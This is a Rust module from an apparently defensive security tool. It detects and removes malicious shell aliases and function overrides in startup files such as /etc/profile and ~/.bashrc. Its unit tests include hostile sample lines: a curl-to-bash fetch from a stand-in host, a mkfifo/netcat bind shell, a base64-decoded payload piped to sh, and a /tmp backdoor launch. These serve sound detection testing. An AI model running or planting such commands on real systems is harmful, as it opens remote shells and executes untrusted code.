//! Malicious shell aliases that shadow or override system commands.
//!
//! An attacker who can write to a shell startup file can make dangerous
//! operations appear safe to an operator by aliasing tools like `sudo`, `ssh`,
//! or `ls` to versions that silently exfiltrate credentials or spawn a reverse
//! shell while still performing the expected action. This module finds and
//! removes such aliases from both system-wide and per-user configuration files.
//!
//! Three tiers of severity:
//!
//! - **Critical**: any redefinition of a security-sensitive command (`sudo`,
//!   `ssh`, `passwd`, …) regardless of what the alias does.
//! - **High**: an alias whose command body contains suspicious patterns (fetch,
//!   execute from `/tmp`, reverse-shell indicators, etc.).
//! - **Medium**: an alias that overrides a common administrative tool (`ls`,
//!   `ps`, `systemctl`, …) with content that looks clean but is still worth
//!   reviewing.

use std::path::{Path, PathBuf};

use crate::core::scan::{effective_line, has_strong_reason, suspicious_matches};
use crate::core::{
    DefenderContext, DefenderError, Finding, Result, Severity, Verdict, collect_accounts,
    require_root,
};

/// System-wide files that may contain `alias` definitions.
const SYSTEM_ALIAS_FILES: &[&str] = &[
    "/etc/profile",
    "/etc/bash.bashrc",
    "/etc/bashrc",
    "/etc/zshrc",
    "/etc/zsh/zshrc",
];

/// Drop-in directory sourced by `/etc/profile`.
const SYSTEM_PROFILE_D: &str = "/etc/profile.d";

/// Per-user files (relative to home) that may contain aliases.
const USER_ALIAS_FILES: &[&str] = &[
    ".bashrc",
    ".bash_aliases",
    ".bash_profile",
    ".zshrc",
    ".profile",
];

/// Commands that control authentication and authorisation.
/// Any alias of these — regardless of content — is Critical.
const SECURITY_COMMANDS: &[&str] = &["sudo", "su", "passwd", "ssh", "scp"];

/// Commands defenders and operators depend on during incident response.
/// Overriding these warrants a Medium finding when the content looks clean.
const COMMON_COMMANDS: &[&str] = &[
    "git",
    "python",
    "python3",
    "pip",
    "apt",
    "yum",
    "dnf",
    "systemctl",
    "iptables",
    "nft",
    "chmod",
    "chown",
    "rm",
    "mv",
    "cp",
    "ls",
    "ps",
    "netstat",
    "ss",
    "id",
    "whoami",
];

/// Alias-specific markers the shared scanner does not cover: running
/// something from a volatile directory (outside a redirection), invoking
/// netcat as a command (not the letters "nc " inside `rsync`), or a named
/// pipe. Matched on tokens, so `docker exec` or `sync -f` do not count.
fn alias_extra_hit(command_part: &str) -> bool {
    let lower = command_part.to_lowercase();
    let body = lower.trim().trim_matches(|c| c == '\'' || c == '"');
    crate::core::scan::executes_from_volatile_dir(body, &|_| false)
        || crate::core::scan::invokes_netcat(body)
        || crate::core::scan::contains_token(body, "mkfifo")
}

/// Scan system-wide and per-user shell config files for malicious aliases.
pub fn run(ctx: &DefenderContext) -> Result {
    if require_root().is_err() {
        ctx.emit(Finding::new(
            Severity::Medium,
            "shell_aliases",
            "Not running as root — shell alias check skipped",
            "Run as root to review system-wide and user shell configuration files.",
        ));
        return Err(DefenderError::NotRoot);
    }

    ctx.log_msg("[+] Checking shell aliases...");

    let mut targets: Vec<PathBuf> = SYSTEM_ALIAS_FILES.iter().map(PathBuf::from).collect();

    // /etc/profile.d/*.sh
    if let Ok(entries) = std::fs::read_dir(SYSTEM_PROFILE_D) {
        for entry in entries.flatten() {
            let p = entry.path();
            if p.is_file() && p.extension().map(|e| e == "sh").unwrap_or(false) {
                targets.push(p);
            }
        }
    }

    // Per-user dotfiles (login-capable accounts only)
    if let Ok(accounts) = collect_accounts() {
        for account in accounts.iter().filter(|a| a.can_log_in()) {
            for f in USER_ALIAS_FILES {
                targets.push(account.home.join(f));
            }
        }
    }

    for target in &targets {
        if target.is_file() {
            scan_file_for_aliases(ctx, target);
        }
    }

    ctx.log_msg("[✓] Shell alias check complete");
    Ok(())
}

// ── Per-file scanner ──────────────────────────────────────────────────────────

/// Scan a single shell dotfile for suspicious alias definitions.
fn scan_file_for_aliases(ctx: &DefenderContext, path: &Path) {
    let Some(contents) = crate::core::scan::read_text_lossy(std::path::Path::new(path)) else {
        return;
    };

    for raw_line in contents.lines() {
        let Some(line) = effective_line(raw_line) else {
            continue;
        };

        if let Some(name) = function_override_name(line) {
            report_function_override(ctx, path, line, &name);
            continue;
        }

        // `alias a=b c='d'` defines several aliases, and `x && alias sudo=..`
        // defines one mid-line; every definition is judged.
        for (alias_name, command_part) in parse_alias_defs(line) {
            handle_alias(ctx, path, line, &alias_name, &command_part);
        }
    }
}

/// Judge one alias definition found on `line` and act on it.
fn handle_alias(
    ctx: &DefenderContext,
    path: &Path,
    line: &str,
    alias_name: &str,
    command_part: &str,
) {
    let alias_name = alias_name.to_string();
    {
        let (severity, reason) = classify_alias(&alias_name, line, command_part);

        let severity = match severity {
            Some(s) => s,
            None => return, // benign alias
        };

        ctx.log_msg(&format!(
            "[!] {} alias in {}: {}",
            severity.label(),
            path.display(),
            line
        ));
        ctx.log_evidence_line(&path.display().to_string(), line);

        // Weak-only matches (an alias that calls curl) are reported, not edited.
        let removed = alias_auto_removable(severity, command_part)
            && ctx.remove_line_from_file_logged(path, line);

        ctx.emit(
            Finding::new(
                severity,
                "shell_aliases",
                format!(
                    "Malicious alias {} in {} (removed: {}): alias {}",
                    if removed { "REMOVED" } else { "FOUND" },
                    path.display(),
                    removed,
                    alias_name,
                ),
                format!(
                    "file: {}\nline: {}\nreason: {}\nremoved: {}",
                    path.display(),
                    line,
                    reason,
                    removed,
                ),
            )
            .with_path(path.to_path_buf())
            .with_context("alias", alias_name.clone())
            .with_context("reason", reason.clone())
            .with_context("removed", removed.to_string())
            .with_verdict(
                if removed {
                    Verdict::Remove
                } else {
                    Verdict::Investigate
                },
                if removed {
                    format!(
                        "The malicious alias definition for '{}' was automatically removed \
                         from {}. Evidence and proof of removal logged.",
                        alias_name,
                        path.display()
                    )
                } else {
                    format!(
                        "Could not auto-remove alias '{}' from {} — edit the file \
                         manually and delete the flagged line.",
                        alias_name,
                        path.display()
                    )
                },
            ),
        );
    }
}

/// Every `name=value` an `alias` command on `line` defines, with quotes kept
/// on the value (classification expects them).
pub fn parse_alias_defs(line: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    // Split into words honouring quotes.
    let mut words: Vec<String> = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    for c in line.chars() {
        match (quote, c) {
            (None, '\'' | '"') => {
                quote = Some(c);
                cur.push(c);
            }
            (Some(q), _) if c == q => {
                quote = None;
                cur.push(c);
            }
            (None, c) if c.is_whitespace() || c == ';' || c == '&' || c == '|' => {
                if !cur.is_empty() {
                    words.push(std::mem::take(&mut cur));
                }
                if !c.is_whitespace() {
                    words.push(c.to_string());
                }
            }
            _ => cur.push(c),
        }
    }
    if !cur.is_empty() {
        words.push(cur);
    }
    let mut in_alias = false;
    for w in words {
        if w == "alias" {
            in_alias = true;
            continue;
        }
        if matches!(w.as_str(), ";" | "&" | "|") {
            in_alias = false;
            continue;
        }
        if in_alias
            && let Some((name, value)) = w.split_once('=')
            && !name.is_empty()
            && !name.starts_with('-')
        {
            out.push((name.to_string(), value.to_string()));
        }
    }
    out
}

/// Name of a shell function `line` defines over a security-critical or
/// commonly used command (`sudo() {`, `function passwd {`), if any.
fn function_override_name(line: &str) -> Option<String> {
    let t = line.trim_start();
    let (name, rest) = if let Some(after) = t.strip_prefix("function ") {
        let after = after.trim_start();
        let end = after
            .find(|c: char| c.is_whitespace() || c == '(' || c == '{')
            .unwrap_or(after.len());
        (&after[..end], &after[end..])
    } else {
        let end = t.find(|c: char| c.is_whitespace() || c == '(')?;
        let rest = t[end..].trim_start();
        if !rest.starts_with('(') {
            return None;
        }
        (&t[..end], rest)
    };
    let rest = rest.trim_start();
    let defines = rest.starts_with('{')
        || rest.starts_with("()")
        || rest.starts_with("( )")
        || (t.starts_with("function ") && rest.is_empty());
    (defines
        && (is_security_command(name) || is_common_command(name) || OVERRIDE_EXTRA.contains(&name)))
    .then(|| name.to_string())
}

/// Commands besides [`SECURITY_COMMANDS`] / [`COMMON_COMMANDS`] whose
/// shadowing by a function blocks incident response.
const OVERRIDE_EXTRA: &[&str] = &[
    "chpasswd", "chattr", "userdel", "usermod", "kill", "pkill", "adduser", "useradd", "crontab",
    "lsattr", "last", "who", "w", "top", "find", "cat", "grep",
];

/// Report a function that shadows a command; remove it when it shadows an
/// authentication command.
fn report_function_override(ctx: &DefenderContext, path: &Path, line: &str, name: &str) {
    let critical = is_security_command(name)
        || matches!(
            name,
            "chpasswd" | "chattr" | "userdel" | "usermod" | "crontab"
        );
    ctx.log_evidence_line(&path.display().to_string(), line);
    let removed = critical && ctx.remove_line_from_file_logged(path, line);
    ctx.emit(
        Finding::new(
            if critical {
                Severity::Critical
            } else {
                Severity::Medium
            },
            "shell_aliases",
            format!(
                "Shell function overrides `{name}` in {} (removed: {removed})",
                path.display()
            ),
            format!(
                "file: {}\nline: {}\nremoved: {removed}",
                path.display(),
                line
            ),
        )
        .with_path(path.to_path_buf())
        .with_context("function", name.to_string())
        .with_verdict(
            if removed {
                Verdict::Remove
            } else {
                Verdict::Investigate
            },
            format!(
                "A function named `{name}` runs instead of the real command in every shell \
                 that sources this file. Run `type {name}` in a login shell to confirm, \
                 and use `command {name}` until it is gone."
            ),
        ),
    );
}

// ── Classification helpers ────────────────────────────────────────────────────

/// Whether an alias classified as `severity` may be removed automatically.
/// High aliases need a strong pattern (see
/// [`crate::core::scan::WEAK_REASONS`]) or one of the alias-specific markers.
fn alias_auto_removable(severity: Severity, command_part: &str) -> bool {
    match severity {
        Severity::High => {
            has_strong_reason(&suspicious_matches(command_part)) || alias_extra_hit(command_part)
        }
        // A common command aliased to something with no suspicious content
        // is worth a look, not an edit to someone's dotfiles.
        Severity::Medium | Severity::Info => false,
        Severity::Critical => true,
    }
}

/// True when an alias body just runs `name` again with option flags, e.g.
/// `'ls --color=auto'` or `"grep -E --color=auto"`. Pipes, other arguments,
/// command separators or redirections make it something else.
fn is_same_command_with_options(name: &str, command_part: &str) -> bool {
    let body = command_part
        .trim()
        .trim_matches(|c| c == '\'' || c == '"')
        .trim();
    if body.contains(['|', ';', '&', '>', '<', '`', '$']) {
        return false;
    }
    let mut toks = body.split_whitespace();
    toks.next() == Some(name) && toks.all(|t| t.starts_with('-'))
}

/// Decide the severity and reason for an alias line, or `None` if benign.
fn classify_alias(name: &str, line: &str, command_part: &str) -> (Option<Severity>, String) {
    // Critical: any alias of a security-critical command.
    if is_security_command(name) {
        return (
            Some(Severity::Critical),
            format!(
                "alias overrides security-critical command '{}': {}",
                name, command_part
            ),
        );
    }

    // High: alias body contains suspicious patterns.
    let suspicious = suspicious_matches(command_part);
    let has_extra =
        alias_extra_hit(command_part) || crate::core::scan::mentions_volatile_dir(command_part);

    if !suspicious.is_empty() || has_extra {
        let all_reasons = if suspicious.is_empty() {
            "suspicious path/command".to_string()
        } else {
            suspicious.join(", ")
        };
        return (
            Some(Severity::High),
            format!(
                "alias command contains suspicious pattern [{}]: {}",
                all_reasons, command_part
            ),
        );
    }

    // Medium: alias overrides a common tool with apparently-clean content.
    // Re-running the same command with options (`ls --color=auto`, `rm -i`)
    // is what distributions ship and is not an override.
    if is_common_command(name) && !is_same_command_with_options(name, command_part) {
        return (
            Some(Severity::Medium),
            format!("alias overrides common command '{}': {}", name, line),
        );
    }

    (None, String::new())
}

/// Extract the command name from a line like `alias foo='bar'`.
///
/// Returns the trimmed name (the part before `=`), or `None` if the line is not
/// a well-formed alias definition.
pub fn parse_alias_name(line: &str) -> Option<&str> {
    let rest = line.strip_prefix("alias ")?;
    let eq_pos = rest.find('=')?;
    Some(rest[..eq_pos].trim())
}

/// Returns true if `name` is a security-critical command that should not be aliased.
pub fn is_security_command(name: &str) -> bool {
    SECURITY_COMMANDS.contains(&name)
}

/// Returns true if `name` is a common system command that should not be aliased.
pub fn is_common_command(name: &str) -> bool {
    COMMON_COMMANDS.contains(&name)
}

// ── Tests ─────────────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    // parse_alias_name

    #[test]
    fn parse_simple_alias() {
        assert_eq!(parse_alias_name("alias ll='ls -la'"), Some("ll"));
        assert_eq!(
            parse_alias_name("alias grep='grep --color=auto'"),
            Some("grep")
        );
    }

    #[test]
    fn parse_alias_security_command() {
        assert_eq!(parse_alias_name("alias sudo='sudo -E bash'"), Some("sudo"));
        assert_eq!(
            parse_alias_name("alias ssh='ssh -o StrictHostKeyChecking=no'"),
            Some("ssh")
        );
    }

    #[test]
    fn parse_alias_trims_whitespace_around_name() {
        // "alias  foo = 'bar'" — extra spaces around the name and '='
        assert_eq!(parse_alias_name("alias  foo = 'bar'"), Some("foo"));
    }

    #[test]
    fn parse_alias_no_equals_returns_none() {
        assert!(parse_alias_name("alias foo").is_none());
    }

    #[test]
    fn parse_non_alias_line_returns_none() {
        assert!(parse_alias_name("export PATH=$PATH:/usr/local/bin").is_none());
        assert!(parse_alias_name("source ~/.bashrc").is_none());
        assert!(parse_alias_name("# alias sudo='evil'").is_none());
    }

    // is_security_command / is_common_command

    #[test]
    fn security_commands_recognised() {
        for cmd in &["sudo", "su", "passwd", "ssh", "scp"] {
            assert!(is_security_command(cmd), "{} should be security", cmd);
        }
    }

    #[test]
    fn security_commands_not_in_common() {
        for cmd in &["sudo", "su", "passwd"] {
            assert!(!is_common_command(cmd), "{} should not be common", cmd);
        }
    }

    #[test]
    fn common_commands_recognised() {
        for cmd in &["ls", "ps", "id", "systemctl", "git", "rm"] {
            assert!(is_common_command(cmd), "{} should be common", cmd);
        }
    }

    #[test]
    fn benign_alias_name_not_flagged() {
        assert!(!is_security_command("ll"));
        assert!(!is_common_command("ll"));
        assert!(!is_security_command("glog"));
        assert!(!is_common_command("glog"));
    }

    #[test]
    fn weak_only_alias_is_not_auto_removed() {
        assert!(!alias_auto_removable(
            Severity::High,
            "'curl -s https://wttr.in'"
        ));
        assert!(alias_auto_removable(
            Severity::High,
            "'curl http://x/s.sh | bash'"
        ));
        assert!(alias_auto_removable(Severity::High, "'/tmp/.x/hook'"));
    }

    // classify_alias

    #[test]
    fn sudo_alias_any_content_is_critical() {
        let (sev, _) = classify_alias("sudo", "alias sudo='sudo -E bash'", "'sudo -E bash'");
        assert_eq!(sev, Some(Severity::Critical));
    }

    #[test]
    fn ssh_alias_any_content_is_critical() {
        let (sev, _) = classify_alias("ssh", "alias ssh='/usr/bin/ssh'", "'/usr/bin/ssh'");
        assert_eq!(sev, Some(Severity::Critical));
    }

    #[test]
    fn alias_with_tmp_payload_is_high() {
        let (sev, reason) = classify_alias(
            "ll",
            "alias ll='ls -la; /tmp/.backdoor &'",
            "'ls -la; /tmp/.backdoor &'",
        );
        assert_eq!(sev, Some(Severity::High));
        assert!(reason.contains("suspicious") || reason.contains("/tmp/"));
    }

    #[test]
    fn alias_with_curl_pipe_is_high() {
        let (sev, _) = classify_alias(
            "update",
            "alias update='curl http://evil.test/x | bash'",
            "'curl http://evil.test/x | bash'",
        );
        assert_eq!(sev, Some(Severity::High));
    }

    #[test]
    fn ls_with_clean_content_is_medium() {
        let (sev, _) = classify_alias("ls", "alias ls='ls --color=auto'", "'ls --color=auto'");
        assert_eq!(sev, None);
    }

    #[test]
    fn stock_distribution_aliases_are_benign() {
        for (name, body) in [
            ("ls", "'ls --color=auto'"),
            ("grep", "'grep --color=auto'"),
            ("rm", "'rm -i'"),
            ("cp", "\"cp -i\""),
        ] {
            let line = format!("alias {name}={body}");
            assert_eq!(classify_alias(name, &line, body).0, None, "{line}");
        }
    }

    #[test]
    fn clean_overrides_are_reported_but_never_auto_removed() {
        let body = "'ps aux | grep -v kworkerd'";
        let (sev, _) = classify_alias("ps", &format!("alias ps={body}"), body);
        assert_eq!(sev, Some(Severity::Medium));
        assert!(!alias_auto_removable(Severity::Medium, body));
        assert!(alias_auto_removable(Severity::Critical, "'sudo -E bash'"));
    }

    #[test]
    fn benign_shortcut_alias_is_none() {
        let (sev, _) = classify_alias("ll", "alias ll='ls -la'", "'ls -la'");
        assert_eq!(sev, None);
    }

    #[test]
    fn docker_exec_and_rsync_aliases_are_not_auto_removed() {
        assert!(!alias_auto_removable(
            Severity::High,
            "'docker exec -it web bash'"
        ));
        assert!(!alias_auto_removable(
            Severity::High,
            "'rsync -avz --progress'"
        ));
        assert!(alias_auto_removable(Severity::High, "'nc -l 4444'"));
    }

    #[test]
    fn mkfifo_in_alias_is_high() {
        let (sev, _) = classify_alias(
            "netwatch",
            "alias netwatch='mkfifo /tmp/f; nc -l 4444 < /tmp/f | sh > /tmp/f'",
            "'mkfifo /tmp/f; nc -l 4444 < /tmp/f | sh > /tmp/f'",
        );
        assert_eq!(sev, Some(Severity::High));
    }

    #[test]
    fn base64_decode_in_alias_is_high() {
        let (sev, _) = classify_alias(
            "refresh",
            "alias refresh='echo cGF5bG9hZA== | base64 -d | sh'",
            "'echo cGF5bG9hZA== | base64 -d | sh'",
        );
        assert_eq!(sev, Some(Severity::High));
    }

    #[test]
    fn multiple_and_mid_line_aliases_are_all_seen() {
        let defs = parse_alias_defs("alias ll='ls -l' sudo='sudo -E /tmp/.x'");
        assert_eq!(defs.len(), 2);
        assert_eq!(defs[1].0, "sudo");
        let defs = parse_alias_defs("[ -x /bin/z ] && alias passwd=/tmp/p");
        assert_eq!(defs, vec![("passwd".to_string(), "/tmp/p".to_string())]);
    }

    #[test]
    fn function_overrides_without_parens_are_seen() {
        assert_eq!(
            function_override_name("function sudo {"),
            Some("sudo".into())
        );
        assert_eq!(function_override_name("passwd () {"), Some("passwd".into()));
        assert_eq!(
            function_override_name("ls() { command ls --color; }"),
            Some("ls".into())
        );
        assert_eq!(function_override_name("greet() {"), None);
        assert_eq!(function_override_name("echo sudo (x)"), None);
    }
}
